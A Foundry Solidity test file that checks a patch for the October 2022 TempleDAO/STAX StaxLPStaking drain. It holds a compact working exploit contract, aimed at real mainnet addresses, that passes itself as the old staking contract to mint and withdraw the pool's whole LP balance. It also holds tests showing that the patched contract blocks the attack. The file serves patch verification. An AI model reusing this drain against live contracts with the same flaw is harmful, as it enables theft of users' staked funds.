// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the TempleDAO / STAX StaxLPStaking drain (Oct 2022).
//
// The fix (patch/fix.diff): migrateStake() only accepts the predecessor staking contract
// the owner registered in a new `oldStakingContract` slot (appended after `migrator`), set
// by a new owner-only setOldStakingContract(). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-10-Templedao_exp --match-path test/Templedao_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IStax {
    function migrateStake(address oldStaking, uint256 amount) external;
    function withdrawAll(bool claim) external;
    function withdraw(uint256 amount, bool claim) external;
    function stake(uint256 amount) external;
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function owner() external view returns (address);
    function migrator() external view returns (address);
    function setMigrator(address) external;
    function setOldStakingContract(address) external;
    function oldStakingContract() external view returns (address);
}

IERC20Like constant XLP = IERC20Like(0xBcB8b7FC9197fEDa75C101fA69d3211b5a30dCD9);
IStax constant STAX = IStax(0xd2869042E12a3506100af1D192b5b04D65137941);

/// The DeFiHackLabs attack from test/Templedao_exp.sol (the same code the Playground deploys
/// as TempledaoDrain): pass itself as `oldStaking`, with a no-op migrateWithdraw().
contract TempledaoDrain {
    function run() external {
        uint256 lpbalance = XLP.balanceOf(address(STAX));
        STAX.migrateStake(address(this), lpbalance);
        STAX.withdrawAll(false);
    }

    function migrateWithdraw(address, uint256) external {}
}

contract TempledaoPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xd2869042e12a3506100af1d192b5b04d65137941.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_725_066);
        vm.label(address(XLP), "xFraxTempleLP");
        vm.label(address(STAX), "StaxLPStaking");
    }

    function _applyPatch() internal {
        vm.etch(address(STAX), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched pool is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsPool() public {
        uint256 poolBefore = XLP.balanceOf(address(STAX));
        TempledaoDrain exploit = new TempledaoDrain();
        exploit.run();
        emit log_named_decimal_uint("vulnerable: pool xLP before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: exploit xLP after", XLP.balanceOf(address(exploit)), 18);
        emit log_named_decimal_uint("vulnerable: pool xLP after", XLP.balanceOf(address(STAX)), 18);
        assertGt(poolBefore, 300_000 ether);
        assertEq(XLP.balanceOf(address(exploit)), poolBefore, "exploit takes the whole pool");
        assertEq(XLP.balanceOf(address(STAX)), 0, "pool emptied");
    }

    /// The patched contract: the same attack reverts and the pool keeps every token.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        assertEq(STAX.oldStakingContract(), address(0), "new slot is empty at the fork block");
        uint256 poolBefore = XLP.balanceOf(address(STAX));
        uint256 supplyBefore = STAX.totalSupply();
        TempledaoDrain exploit = new TempledaoDrain();

        vm.expectRevert("invalid oldStaking");
        exploit.run();

        emit log_named_decimal_uint("patched: pool xLP after", XLP.balanceOf(address(STAX)), 18);
        emit log_named_decimal_uint("patched: exploit xLP after", XLP.balanceOf(address(exploit)), 18);
        assertEq(XLP.balanceOf(address(STAX)), poolBefore, "pool keeps its LP");
        assertEq(XLP.balanceOf(address(exploit)), 0, "attacker gets nothing");
        assertEq(STAX.balanceOf(address(exploit)), 0, "no phantom stake");
        assertEq(STAX.totalSupply(), supplyBefore, "totalSupply unchanged");

        // Registering a predecessor does not let anyone else's contract through either.
        vm.prank(STAX.owner());
        STAX.setOldStakingContract(makeAddr("predecessor"));
        vm.expectRevert("invalid oldStaking");
        exploit.run();
        assertEq(XLP.balanceOf(address(STAX)), poolBefore, "pool still intact");
    }

    /// Only the owner can register the predecessor.
    function test_patched_onlyOwnerSetsOldStaking() public {
        _applyPatch();
        vm.prank(makeAddr("mallory"));
        vm.expectRevert("Ownable: caller is not the owner");
        STAX.setOldStakingContract(makeAddr("mallory"));
    }

    /// The migration feature still works from a real, registered predecessor: a user staked
    /// in an old StaxLPStaking (the original runtime, with the patched pool as its migrator)
    /// moves the stake across and can withdraw it.
    function test_patched_migrationFromRegisteredPredecessorWorks() public {
        // The predecessor: the ORIGINAL StaxLPStaking code at a fresh address, staking the same token.
        address old = makeAddr("oldStaking");
        vm.etch(old, address(STAX).code);
        address owner = STAX.owner();
        vm.store(old, bytes32(uint256(0)), bytes32(uint256(uint160(owner)))); // Ownable._owner
        vm.store(old, bytes32(uint256(1)), bytes32(uint256(uint160(address(XLP))))); // stakingToken
        vm.prank(owner);
        IStax(old).setMigrator(address(STAX)); // old.migrateWithdraw is onlyMigrator

        _applyPatch();
        vm.prank(owner);
        STAX.setOldStakingContract(old);

        address alice = makeAddr("alice");
        uint256 amount = 1_000 ether;
        deal(address(XLP), alice, amount);
        vm.startPrank(alice);
        XLP.approve(old, amount);
        IStax(old).stake(amount);
        assertEq(IStax(old).balanceOf(alice), amount);

        uint256 poolBefore = XLP.balanceOf(address(STAX));
        uint256 supplyBefore = STAX.totalSupply();
        STAX.migrateStake(old, amount);
        assertEq(IStax(old).balanceOf(alice), 0, "stake left the old contract");
        assertEq(XLP.balanceOf(old), 0, "old contract sent its LP");
        assertEq(STAX.balanceOf(alice), amount, "stake credited in the new contract");
        assertEq(XLP.balanceOf(address(STAX)), poolBefore + amount, "real LP arrived");
        assertEq(STAX.totalSupply(), supplyBefore + amount);

        // Cannot migrate more than the old balance.
        vm.expectRevert("Not enough staked tokens");
        STAX.migrateStake(old, 1);

        STAX.withdrawAll(false);
        vm.stopPrank();
        assertEq(XLP.balanceOf(alice), amount, "alice withdraws her LP");
        assertEq(XLP.balanceOf(address(STAX)), poolBefore, "pool back to the honest deposits");
    }

    /// Plain staking and withdrawing are untouched by the patch.
    function test_patched_stakeAndWithdrawStillWork() public {
        _applyPatch();
        address bob = makeAddr("bob");
        deal(address(XLP), bob, 50 ether);
        vm.startPrank(bob);
        XLP.approve(address(STAX), 50 ether);
        STAX.stake(50 ether);
        assertEq(STAX.balanceOf(bob), 50 ether);
        STAX.withdraw(20 ether, false);
        vm.stopPrank();
        assertEq(STAX.balanceOf(bob), 30 ether);
        assertEq(XLP.balanceOf(bob), 20 ether);
    }
}
